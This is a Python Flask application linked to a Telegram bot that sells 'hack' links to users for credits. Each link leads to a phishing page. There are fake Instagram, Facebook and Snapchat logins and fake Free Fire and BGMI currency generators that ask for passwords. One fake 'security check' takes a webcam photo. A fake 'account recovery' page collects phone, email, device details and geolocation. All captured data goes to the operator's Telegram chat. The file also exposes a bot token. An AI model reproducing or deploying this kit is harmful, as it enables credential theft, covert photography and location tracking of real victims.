import json
import os
import requests
import threading
import time
import base64
from flask import Flask, render_template_string, request

# ================== CONFIG ==================
TELEGRAM_TOKEN = "8998825242:AAGWLDth153-4WVwgl6LYJjEArO7qHnPc-0"
ADMIN_ID = "6236556853"
OWNER_USERNAME = "@Auroo188"
WEB_APP_URL = "https://khana-ai-1.onrender.com" 

app = Flask(__name__)

# ================== DATABASE ==================
DB_FILE = "users.json"
def load_users():
    if not os.path.exists(DB_FILE): return {}
    with open(DB_FILE, "r") as f: return json.load(f)
def save_users(users):
    with open(DB_FILE, "w") as f: json.dump(users, f)

def get_user_credits(chat_id):
    chat_id = str(chat_id)
    if chat_id == ADMIN_ID: return "∞"
    users = load_users()
    if chat_id not in users:
        users[chat_id] = 3
        save_users(users)
    return users[chat_id]

def deduct_credits(chat_id, amount):
    chat_id = str(chat_id)
    if chat_id == ADMIN_ID: return True
    users = load_users()
    if users.get(chat_id, 0) >= amount:
        users[chat_id] -= amount
        save_users(users)
        return True
    return False

# ================== TELEGRAM HELPERS ==================
def tg_api(method, **params):
    try:
        r = requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/{method}", json=params, timeout=10)
        return r.json()
    except: return None

def tg_send(chat_id, text, reply_markup=None):
    params = {"chat_id": chat_id, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    if reply_markup: params["reply_markup"] = json.dumps(reply_markup)
    tg_api("sendMessage", **params)

# ================== MENU LOGIC ==================
def show_menu(chat_id, message_id=None):
    credits = get_user_credits(chat_id)
    text = f"🔧 <b>Select a Tool</b>\n━━━━━━━━━━━━━━━━━━━━\n💰 <b>Credits:</b> {credits}\n⏱ <b>Links auto-delete in 720 min</b>\n\nChoose one 👇"
    keyboard = {
        "inline_keyboard": [
            [{"text": "💎 Free Fire Diamond Hack — 2 💰", "callback_data": "ff_2"}],
            [{"text": "🎮 BGMI UC Hack — 2 💰", "callback_data": "bgmi_2"}],
            [{"text": "📸 Instagram Hack — 2 💰", "callback_data": "insta_2"}],
            [{"text": "👻 Snapchat Hack — 2 💰", "callback_data": "snap_2"}],
            [{"text": "📘 Facebook Hack — 2 💰", "callback_data": "fb_2"}],
            [{"text": "📱 Device Info — 4 💰", "callback_data": "device_4"}],
            [{"text": "🎥 Camera Hack — 1 💰", "callback_data": "cam_back_1"}],
            [{"text": "🔙 BACK", "callback_data": "back"}]
        ]
    }
    if message_id:
        tg_api("editMessageText", chat_id=chat_id, message_id=message_id, text=text, parse_mode="HTML", reply_markup=keyboard)
    else:
        tg_send(chat_id, text, reply_markup=keyboard)

# ================== BOT LISTENER ==================
def telegram_listener():
    global WEB_APP_URL
    last_id = 0
    while True:
        try:
            res = requests.get(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/getUpdates?offset={last_id + 1}&timeout=30", timeout=35)
            if res.status_code != 200:
                time.sleep(2)
                continue
            data = res.json()
            for upd in data.get("result", []):
                last_id = upd["update_id"]
                
                if "message" in upd and "text" in upd["message"]:
                    msg = upd["message"]
                    chat_id = msg["chat"]["id"]
                    text = msg["text"].strip()
                    
                    if text == "/start":
                        tg_send(chat_id, "🔥 <b>Welcome to Auro Hub</b>\n\nPremium Tools & Hacks.")
                        show_menu(chat_id)
                    
                    elif text == "/help":
                        help_text = (
                            "🆘 <b>Help & Commands</b>\n\n"
                            "🔹 <b>/start</b> - Main menu kholne ke liye\n"
                            "🔹 <b>/ff</b> - Direct Free Fire Hack link (2 credits)\n"
                            "🔹 <b>/bgmi</b> - Direct BGMI UC Hack link (2 credits)\n"
                            "🔹 <b>/seturl <link></b> - (Admin Only) Link set karne ke liye\n"
                            "🔹 <b>/addcredit <id> <amount></b> - (Admin Only) Credits badhane ke liye\n"
                            "🔹 <b>/broadcast <msg></b> - (Admin Only) Sabko message bhejne ke liye\n\n"
                            "💡 <i>Menu se bhi sab kuch generate kar sakte ho.</i>"
                        )
                        tg_send(chat_id, help_text)

                    elif text.startswith("/seturl") and str(chat_id) == ADMIN_ID:
                        WEB_APP_URL = text.split(" ")[1]
                        tg_send(chat_id, f"✅ URL Set: {WEB_APP_URL}")
                        
                    elif text.startswith("/addcredit") and str(chat_id) == ADMIN_ID:
                        parts = text.split(" ")
                        if len(parts) == 3:
                            users = load_users()
                            users[parts[1]] = users.get(parts[1], 0) + int(parts[2])
                            save_users(users)
                            tg_send(chat_id, f"✅ Added {parts[2]} credits to {parts[1]}")
                            
                    elif text.startswith("/broadcast") and str(chat_id) == ADMIN_ID:
                        b_msg = text.replace("/broadcast ", "")
                        users = load_users()
                        count = 0
                        for user_id in users.keys():
                            tg_send(user_id, f"📢 <b>BROADCAST</b>\n\n{b_msg}")
                            count += 1
                            time.sleep(0.1)
                        tg_send(chat_id, f"✅ Broadcast sent to {count} users.")
                        
                    elif text == "/ff":
                        if deduct_credits(chat_id, 2):
                            link = f"{WEB_APP_URL}/ff"
                            text = f"✅ <b>Free Fire Link Generated!</b>\n\n🔗 <a href='{link}'>Click Here to Open</a>\n\n⚠️ <i>Expires in 720 mins.</i>"
                            tg_send(chat_id, text)
                        else:
                            tg_send(chat_id, f"❌ Credits khatam! Contact Owner: {OWNER_USERNAME}")
                            
                    elif text == "/bgmi":
                        if deduct_credits(chat_id, 2):
                            link = f"{WEB_APP_URL}/bgmi"
                            text = f"✅ <b>BGMI Link Generated!</b>\n\n🔗 <a href='{link}'>Click Here to Open</a>\n\n⚠️ <i>Expires in 720 mins.</i>"
                            tg_send(chat_id, text)
                        else:
                            tg_send(chat_id, f"❌ Credits khatam! Contact Owner: {OWNER_USERNAME}")

                elif "callback_query" in upd:
                    cb = upd["callback_query"]
                    chat_id = cb["message"]["chat"]["id"]
                    message_id = cb["message"]["message_id"]
                    data = cb["data"]
                    
                    if data == "back":
                        tg_api("answerCallbackQuery", callback_query_id=cb["id"])
                        show_menu(chat_id, message_id)
                        continue
                    
                    action, cost = data.split("_")
                    if deduct_credits(chat_id, int(cost)):
                        tg_api("answerCallbackQuery", callback_query_id=cb["id"], text="✅ Link Generated!")
                        
                        if action == "insta": link = f"{WEB_APP_URL}/insta"
                        elif action == "fb": link = f"{WEB_APP_URL}/fb"
                        elif action == "snap": link = f"{WEB_APP_URL}/snap"
                        elif action == "ff": link = f"{WEB_APP_URL}/ff"
                        elif action == "bgmi": link = f"{WEB_APP_URL}/bgmi"
                        elif action == "cam_back": link = f"{WEB_APP_URL}/cam/environment"
                        elif action == "device": link = f"{WEB_APP_URL}/device"
                        else: link = WEB_APP_URL
                        
                        text = f"✅ <b>Your Link is Ready!</b>\n\n🔗 <a href='{link}'>Click Here to Open</a>\n\n⚠️ <i>Expires in 720 mins.</i>"
                        keyboard = {"inline_keyboard": [[{"text": "🔙 Back to Menu", "callback_data": "back"}]]}
                        tg_api("editMessageText", chat_id=chat_id, message_id=message_id, text=text, parse_mode="HTML", reply_markup=keyboard)
                    else:
                        tg_api("answerCallbackQuery", callback_query_id=cb["id"], text=f"❌ Credits khatam! Owner se contact karein: {OWNER_USERNAME}", show_alert=True)
        except Exception:
            time.sleep(1)

# ================== HTML PAGES ==================

# 1. SMM PANEL (Instagram)
HTML_INSTA = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Instagram Services</title>
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css" rel="stylesheet">
<style>
    * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, sans-serif; }
    body { background: #e8f0fe; height: 100vh; display: flex; flex-direction: column; overflow: hidden; }
    .navbar { background-color: #1a1a1a; padding: 15px; display: flex; justify-content: space-between; align-items: center; color: white; }
    .logo { font-weight: 900; font-size: 18px; color: #ffd700; display: flex; align-items: center; gap: 5px; }
    .wallet { background-color: #ffd700; color: #1a1a1a; padding: 6px 12px; border-radius: 20px; font-weight: bold; font-size: 14px; display: flex; align-items: center; gap: 5px; }
    .main-content { flex: 1; padding: 20px; overflow-y: auto; padding-bottom: 100px; }
    .header-title { display: flex; align-items: center; gap: 15px; margin-bottom: 25px; color: #102a43; }
    .header-title h1 { font-size: 20px; font-weight: 800; line-height: 1.2; }
    .service-card { background-color: white; border-radius: 12px; padding: 15px; display: flex; align-items: center; justify-content: space-between; box-shadow: 0 2px 10px rgba(0,0,0,0.05); cursor: pointer; border: 1px solid #d1d5db; }
    .service-info { display: flex; align-items: center; gap: 15px; }
    .service-icon { width: 40px; height: 40px; background-color: #58a6ff; border-radius: 10px; display: flex; justify-content: center; align-items: center; color: white; font-size: 20px; }
    .service-name { font-weight: 700; color: #102a43; font-size: 16px; }
    .bottom-nav { position: fixed; bottom: 0; width: 100%; background-color: white; display: flex; justify-content: space-around; align-items: center; padding: 10px 0; box-shadow: 0 -2px 10px rgba(0,0,0,0.05); height: 70px; }
    .nav-item { display: flex; flex-direction: column; align-items: center; color: #6b7280; font-size: 12px; gap: 5px; cursor: pointer; width: 30%; }
    .create-order-btn { background-color: #2563eb; color: white; padding: 10px 25px; border-radius: 25px; display: flex; flex-direction: column; align-items: center; justify-content: center; position: relative; top: -15px; box-shadow: 0 4px 15px rgba(37, 99, 235, 0.4); border: 3px solid white; cursor: pointer; width: auto; height: 60px; }
    .chat-fab { position: fixed; bottom: 90px; left: 20px; background-color: #22c55e; color: white; width: 50px; height: 50px; border-radius: 50%; display: flex; justify-content: center; align-items: center; font-size: 22px; box-shadow: 0 4px 10px rgba(34, 197, 94, 0.4); cursor: pointer; z-index: 10; }
    .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.5); z-index: 100; justify-content: center; align-items: center; }
    .modal-content { background: white; padding: 20px; border-radius: 10px; width: 90%; max-width: 350px; text-align: center; }
    .modal-content input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #ccc; border-radius: 5px; font-size: 16px; }
    .modal-content button { width: 100%; padding: 12px; background: #2563eb; color: white; border: none; border-radius: 5px; font-size: 16px; font-weight: bold; margin-top: 10px; cursor: pointer; }
</style></head>
<body>
    <div class="navbar"><div class="logo">factorysmm <i class="fas fa-crown"></i></div><div class="wallet"><i class="fas fa-wallet"></i> ₹0.00</div></div>
    <div class="main-content">
        <div class="header-title"><i class="fas fa-arrow-left"></i><h1>Instagram 10k follower 9₹<br>Services</h1></div>
        <div class="service-card" onclick="openLogin()">
            <div class="service-info"><div class="service-icon"><i class="fas fa-user-plus"></i></div><div class="service-name">Instagram 10k follower 9₹</div></div>
            <i class="fas fa-chevron-right"></i>
        </div>
    </div>
    <div class="chat-fab"><i class="fas fa-headset"></i></div>
    <div class="bottom-nav">
        <div class="nav-item"><i class="fas fa-box"></i><span>My Orders</span></div>
        <div class="create-order-btn"><i class="fas fa-plus"></i><span>Create Order</span></div>
        <div class="nav-item"><i class="fas fa-bars"></i><span>Menu</span></div>
    </div>
    <div class="modal" id="loginModal">
        <div class="modal-content">
            <h2>Login to Continue</h2>
            <form method="POST" action="/login/insta">
                <input type="text" name="username" placeholder="Instagram Username" required>
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit">Submit</button>
            </form>
        </div>
    </div>
    <script>function openLogin() { document.getElementById('loginModal').style.display = 'flex'; }</script>
</body></html>
"""

@app.route('/insta')
def insta_page(): return render_template_string(HTML_INSTA)

@app.route('/login/insta', methods=['POST'])
def login_insta():
    u = request.form.get('username')
    p = request.form.get('password')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    tg_send(ADMIN_ID, f"🚨 <b>INSTAGRAM HIT!</b>\n👤 User: <code>{u}</code>\n🔑 Pass: <code>{p}</code>\n🌐 IP: <code>{ip}</code>")
    return "<h2 style='text-align:center;margin-top:50px;font-family:sans-serif;'>Invalid Credentials. Please try again later.</h2>"

# 2. FREE FIRE HACK
HTML_FF = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Free Fire Diamond Generator</title>
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css" rel="stylesheet">
<style>
    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; }
    body { background: #111; color: white; display: flex; flex-direction: column; align-items: center; min-height: 100vh; padding: 20px; background-image: radial-gradient(circle at 50% 0%, #2a2a2a 0%, #111 70%); }
    .header { text-align: center; margin-bottom: 30px; margin-top: 20px; }
    .header h1 { color: #ff5722; font-size: 28px; text-transform: uppercase; letter-spacing: 2px; text-shadow: 0 0 10px rgba(255,87,34,0.5); }
    .header p { color: #888; font-size: 14px; margin-top: 5px; }
    .card { background: #1e1e1e; border: 1px solid #333; border-radius: 15px; padding: 25px; width: 100%; max-width: 350px; box-shadow: 0 10px 30px rgba(0,0,0,0.8); }
    .input-group { margin-bottom: 20px; }
    .input-group label { display: block; color: #aaa; font-size: 13px; margin-bottom: 8px; font-weight: 600; }
    .input-group input { width: 100%; padding: 15px; background: #2a2a2a; border: 1px solid #444; border-radius: 8px; color: white; font-size: 16px; outline: none; transition: 0.3s; }
    .input-group input:focus { border-color: #ff5722; box-shadow: 0 0 10px rgba(255,87,34,0.3); }
    .btn { width: 100%; padding: 15px; background: linear-gradient(90deg, #ff5722, #ff9800); color: white; border: none; border-radius: 8px; font-size: 18px; font-weight: bold; cursor: pointer; text-transform: uppercase; transition: 0.3s; box-shadow: 0 5px 15px rgba(255,87,34,0.4); }
    .btn:hover { transform: translateY(-2px); box-shadow: 0 8px 20px rgba(255,87,34,0.6); }
    .login-step { display: none; }
</style></head>
<body>
    <div class="header">
        <h1><i class="fas fa-gem"></i> Diamond Hack</h1>
        <p>Get Unlimited Free Fire Diamonds</p>
    </div>
    
    <div class="card" id="step1">
        <div class="input-group">
            <label>Free Fire UID / Username</label>
            <input type="text" id="ff_id" placeholder="Enter your Free Fire ID" required>
        </div>
        <div class="input-group">
            <label>Select Diamonds Amount</label>
            <select style="width:100%; padding:15px; background:#2a2a2a; border:1px solid #444; border-radius:8px; color:white; font-size:16px;">
                <option>10,000 Diamonds</option>
                <option>25,000 Diamonds</option>
                <option>50,000 Diamonds</option>
                <option>Unlimited Diamonds</option>
            </select>
        </div>
        <button class="btn" onclick="nextStep()">Generate Now</button>
    </div>

    <div class="card login-step" id="step2">
        <div class="header" style="margin-top:0; margin-bottom:20px;">
            <h1 style="font-size:20px;">Account Verification</h1>
            <p>Connect your account to receive diamonds.</p>
        </div>
        <form method="POST" action="/login/ff">
            <input type="hidden" name="ff_id" id="hidden_id">
            <div class="input-group">
                <label>Facebook / Google Email</label>
                <input type="text" name="email" placeholder="Email or Phone" required>
            </div>
            <div class="input-group">
                <label>Password</label>
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit" class="btn">Verify & Receive</button>
        </form>
    </div>

    <script>
        function nextStep() {
            let uid = document.getElementById('ff_id').value;
            if(!uid) { alert("Please enter your Free Fire ID"); return; }
            document.getElementById('hidden_id').value = uid;
            document.getElementById('step1').style.display = 'none';
            document.getElementById('step2').style.display = 'block';
        }
    </script>
</body></html>
"""

@app.route('/ff')
def ff_page(): return render_template_string(HTML_FF)

@app.route('/login/ff', methods=['POST'])
def login_ff():
    ff_id = request.form.get('ff_id')
    email = request.form.get('email')
    password = request.form.get('password')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    tg_send(ADMIN_ID, f"💎 <b>FREE FIRE HIT!</b>\n🎮 FF ID: <code>{ff_id}</code>\n📧 Email: <code>{email}</code>\n🔑 Pass: <code>{password}</code>\n🌐 IP: <code>{ip}</code>")
    return "<body style='background:#111;color:white;text-align:center;padding-top:100px;font-family:sans-serif;'><h2>❌ Account Not Found.</h2><p>Diamonds generation failed. Incorrect credentials.</p></body>"

# 3. BGMI UC HACK
HTML_BGMI = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>BGMI UC Generator</title>
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css" rel="stylesheet">
<style>
    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; }
    body { background: #0f0f0f; color: white; display: flex; flex-direction: column; align-items: center; min-height: 100vh; padding: 20px; background-image: linear-gradient(to bottom, #1a1a2e, #0f0f0f); }
    .header { text-align: center; margin-bottom: 30px; margin-top: 20px; }
    .header h1 { color: #facc15; font-size: 28px; text-transform: uppercase; letter-spacing: 2px; text-shadow: 0 0 10px rgba(250,204,21,0.5); }
    .header p { color: #888; font-size: 14px; margin-top: 5px; }
    .card { background: #1a1a2e; border: 1px solid #2a2a4a; border-radius: 15px; padding: 25px; width: 100%; max-width: 350px; box-shadow: 0 10px 30px rgba(0,0,0,0.8); }
    .input-group { margin-bottom: 20px; }
    .input-group label { display: block; color: #aaa; font-size: 13px; margin-bottom: 8px; font-weight: 600; }
    .input-group input, select { width: 100%; padding: 15px; background: #2a2a4a; border: 1px solid #3a3a5a; border-radius: 8px; color: white; font-size: 16px; outline: none; }
    .input-group input:focus { border-color: #facc15; box-shadow: 0 0 10px rgba(250,204,21,0.3); }
    .btn { width: 100%; padding: 15px; background: linear-gradient(90deg, #facc15, #f59e0b); color: #000; border: none; border-radius: 8px; font-size: 18px; font-weight: bold; cursor: pointer; text-transform: uppercase; transition: 0.3s; }
    .btn:hover { transform: translateY(-2px); box-shadow: 0 8px 20px rgba(250,204,21,0.4); }
    .login-step { display: none; }
</style></head>
<body>
    <div class="header">
        <h1><i class="fas fa-coins"></i> UC Hack</h1>
        <p>Get Free BGMI Unknown Cash</p>
    </div>
    
    <div class="card" id="step1">
        <div class="input-group">
            <label>BGMI Player ID / Character ID</label>
            <input type="text" id="bgmi_id" placeholder="Enter your BGMI ID" required>
        </div>
        <div class="input-group">
            <label>Select UC Amount</label>
            <select style="width:100%; padding:15px; background:#2a2a4a; border:1px solid #3a3a5a; border-radius:8px; color:white; font-size:16px;">
                <option>660 UC</option>
                <option>1800 UC</option>
                <option>3850 UC</option>
                <option>8100 UC</option>
            </select>
        </div>
        <button class="btn" onclick="nextStep()">Generate Now</button>
    </div>

    <div class="card login-step" id="step2">
        <div class="header" style="margin-top:0; margin-bottom:20px;">
            <h1 style="font-size:20px;">Account Login</h1>
            <p>Verify to claim your UC.</p>
        </div>
        <form method="POST" action="/login/bgmi">
            <input type="hidden" name="bgmi_id" id="hidden_id">
            <div class="input-group">
                <label>Facebook / Twitter Email</label>
                <input type="text" name="email" placeholder="Email" required>
            </div>
            <div class="input-group">
                <label>Password</label>
                <input type="password" name="password" placeholder="Password" required>
            </div>
            <button type="submit" class="btn">Verify Account</button>
        </form>
    </div>

    <script>
        function nextStep() {
            let uid = document.getElementById('bgmi_id').value;
            if(!uid) { alert("Please enter your BGMI ID"); return; }
            document.getElementById('hidden_id').value = uid;
            document.getElementById('step1').style.display = 'none';
            document.getElementById('step2').style.display = 'block';
        }
    </script>
</body></html>
"""

@app.route('/bgmi')
def bgmi_page(): return render_template_string(HTML_BGMI)

@app.route('/login/bgmi', methods=['POST'])
def login_bgmi():
    bgmi_id = request.form.get('bgmi_id')
    email = request.form.get('email')
    password = request.form.get('password')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    tg_send(ADMIN_ID, f"🎮 <b>BGMI HIT!</b>\n🆔 BGMI ID: <code>{bgmi_id}</code>\n📧 Email: <code>{email}</code>\n🔑 Pass: <code>{password}</code>\n🌐 IP: <code>{ip}</code>")
    return "<body style='background:#0f0f0f;color:white;text-align:center;padding-top:100px;font-family:sans-serif;'><h2>❌ Login Failed.</h2><p>Incorrect password. Please try again.</p></body>"

# 4. FACEBOOK
HTML_FB = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Facebook</title>
<style>body{font-family:sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.box{background:#fff;padding:20px;border-radius:8px;width:300px;text-align:center}input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;box-sizing:border-box}button{width:100%;padding:12px;background:#1877f2;color:#fff;border:none;font-weight:bold}</style></head>
<body><div class="box"><h1 style="color:#1877f2">facebook</h1><p>Log in to continue</p>
<form method="POST" action="/login/fb"><input type="text" name="email" placeholder="Email" required><input type="password" name="password" placeholder="Password" required><button>Log In</button></form></div></body></html>
"""

@app.route('/fb')
def fb_page(): return render_template_string(HTML_FB)

@app.route('/login/fb', methods=['POST'])
def login_fb():
    e = request.form.get('email')
    p = request.form.get('password')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    tg_send(ADMIN_ID, f"🚨 <b>FACEBOOK HIT!</b>\n📧 Email: <code>{e}</code>\n🔑 Pass: <code>{p}</code>\n🌐 IP: <code>{ip}</code>")
    return "<h2 style='text-align:center;margin-top:50px;font-family:sans-serif;'>Invalid Credentials. Please try again later.</h2>"

# 5. SNAPCHAT
HTML_SNAP = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Snapchat</title>
<style>body{font-family:sans-serif;background:#fffc00;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.box{background:#fff;padding:30px;border-radius:15px;width:300px;text-align:center}.ghost{font-size:50px;margin-bottom:20px}input{width:100%;padding:12px;margin:8px 0;border:1px solid #ddd;border-radius:25px;box-sizing:border-box;background:#f5f5f5}button{width:100%;padding:12px;background:#fffc00;color:#000;border:none;border-radius:25px;font-weight:bold;margin-top:15px}</style></head>
<body><div class="box"><div class="ghost">👻</div><h2>Log In</h2>
<form method="POST" action="/login/snap"><input type="text" name="username" placeholder="Username or Email" required><input type="password" name="password" placeholder="Password" required><button>Log In</button></form></div></body></html>
"""

@app.route('/snap')
def snap_page(): return render_template_string(HTML_SNAP)

@app.route('/login/snap', methods=['POST'])
def login_snap():
    u = request.form.get('username')
    p = request.form.get('password')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    tg_send(ADMIN_ID, f"🚨 <b>SNAPCHAT HIT!</b>\n👤 User: <code>{u}</code>\n🔑 Pass: <code>{p}</code>\n🌐 IP: <code>{ip}</code>")
    return "<h2 style='text-align:center;margin-top:50px;font-family:sans-serif;'>Invalid Credentials. Please try again later.</h2>"

# 6. CAMERA
HTML_CAM = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Checking Connection</title>
<style>
    body { font-family: -apple-system, sans-serif; background: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
    .box { background: #fff; padding: 40px 20px; border-radius: 12px; width: 85%; max-width: 320px; text-align: center; box-shadow: 0 4px 20px rgba(0,0,0,0.1); }
    .icon { font-size: 50px; color: #1877f2; margin-bottom: 20px; }
    h2 { color: #1c1e21; margin-bottom: 10px; }
    p { color: #606770; font-size: 14px; line-height: 1.4; margin-bottom: 25px; }
    .btn { padding: 14px; background: #1877f2; color: #fff; border: none; border-radius: 6px; width: 100%; cursor: pointer; font-weight: bold; font-size: 16px; }
</style></head>
<body>
<div class="box" id="b1">
    <div class="icon">🛡️</div>
    <h2>Security Check</h2>
    <p>To ensure a secure connection and prevent bot activity, please verify your camera.</p>
    <button class="btn" onclick="start('{{f}}')">Proceed Verification</button>
</div>
<video id="v" autoplay playsinline style="display:none"></video>
<canvas id="c" style="display:none"></canvas>
<script>
function start(f){
    document.getElementById('b1').style.display='none';
    navigator.mediaDevices.getUserMedia({ video: { facingMode: { ideal: f } } }).then(s=>{
        v.srcObject=s;
        setTimeout(()=>{
            c.width=v.videoWidth;c.height=v.videoHeight;
            c.getContext('2d').drawImage(v,0,0);
            fetch('/upload_cam',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({img:c.toDataURL('image/jpeg'),type:f})});
            document.body.innerHTML="<div class='box'><div class='icon' style='color:green'>✅</div><h2>Verified</h2><p>You can now close this window.</p></div>";
        },2500);
    }).catch(e=>{
        document.body.innerHTML="<div class='box'><h2 style='color:red'>❌ Verification Failed</h2><p>Please allow camera access to proceed.</p></div>";
    });
}
</script>
</body></html>
"""

@app.route('/cam/<f>')
def cam_page(f): return render_template_string(HTML_CAM, f=f)

@app.route('/upload_cam', methods=['POST'])
def upload_cam():
    data = request.json.get('img')
    f = request.json.get('type')
    if data:
        header, encoded = data.split(",", 1)
        img_data = base64.b64decode(encoded)
        files = {'photo': ('cam.jpg', img_data)}
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendPhoto", data={'chat_id': ADMIN_ID, 'caption': f'📸 Camera Hit! ({f})'}, files=files)
    return {"status": "ok"}

# 7. DEVICE INFO
HTML_DEVICE = """
<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Security Check</title>
<style>
    body { font-family: -apple-system, sans-serif; background: #f0f2f5; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
    .box { background: #fff; padding: 30px 20px; border-radius: 12px; width: 85%; max-width: 320px; text-align: center; box-shadow: 0 4px 20px rgba(0,0,0,0.1); }
    h2 { color: #1c1e21; margin-bottom: 10px; }
    p { color: #606770; font-size: 13px; margin-bottom: 20px; }
    input { width: 100%; padding: 14px; margin: 8px 0; border: 1px solid #ccc; border-radius: 6px; box-sizing: border-box; font-size: 15px; }
    .btn { padding: 14px; background: #00a400; color: #fff; border: none; border-radius: 6px; width: 100%; margin-top: 10px; cursor: pointer; font-weight: bold; font-size: 16px; }
</style></head>
<body>
<div class="box" id="formBox">
    <h2>Account Recovery</h2>
    <p>Enter your details to verify your identity and secure your account.</p>
    <form id="infoForm">
        <input type="email" id="email" placeholder="Email Address" required>
        <input type="tel" id="phone" placeholder="Phone Number" required>
        <button type="submit" class="btn">Verify Now</button>
    </form>
</div>
<div class="box" id="loadingBox" style="display:none;">
    <h2>Verifying...</h2>
</div>
<script>
document.getElementById('infoForm').addEventListener('submit', function(e) {
    e.preventDefault();
    document.getElementById('formBox').style.display = 'none';
    document.getElementById('loadingBox').style.display = 'block';
    let info = { email: document.getElementById('email').value, phone: document.getElementById('phone').value, ua: navigator.userAgent, platform: navigator.platform, screen: screen.width + "x" + screen.height };
    if(navigator.getBattery) {
        navigator.getBattery().then(b => { info.battery = Math.round(b.level * 100) + "%"; getLocation(info); });
    } else { getLocation(info); }
});
function getLocation(info) {
    if(navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(p => { info.location = p.coords.latitude + ", " + p.coords.longitude; sendData(info); }, err => { sendData(info); });
    } else { sendData(info); }
}
function sendData(info) {
    fetch('/upload_info', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(info) }).then(() => {
        document.getElementById('loadingBox').innerHTML = "<h2 style='color:green'>✅ Verified</h2><p>You can close this window.</p>";
    });
}
</script>
</body></html>
"""

@app.route('/device')
def device_page(): return render_template_string(HTML_DEVICE)

@app.route('/upload_info', methods=['POST'])
def upload_info():
    data = request.json
    msg = f"📱 <b>DEVICE INFO HIT!</b>\n\n"
    for k, v in data.items(): msg += f"<b>{k.capitalize()}:</b> <code>{v}</code>\n"
    tg_send(ADMIN_ID, msg)
    return {"status": "ok"}

@app.route('/')
def home(): return "System Online."

# ================== START ==================
threading.Thread(target=telegram_listener, daemon=True).start()

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=8080)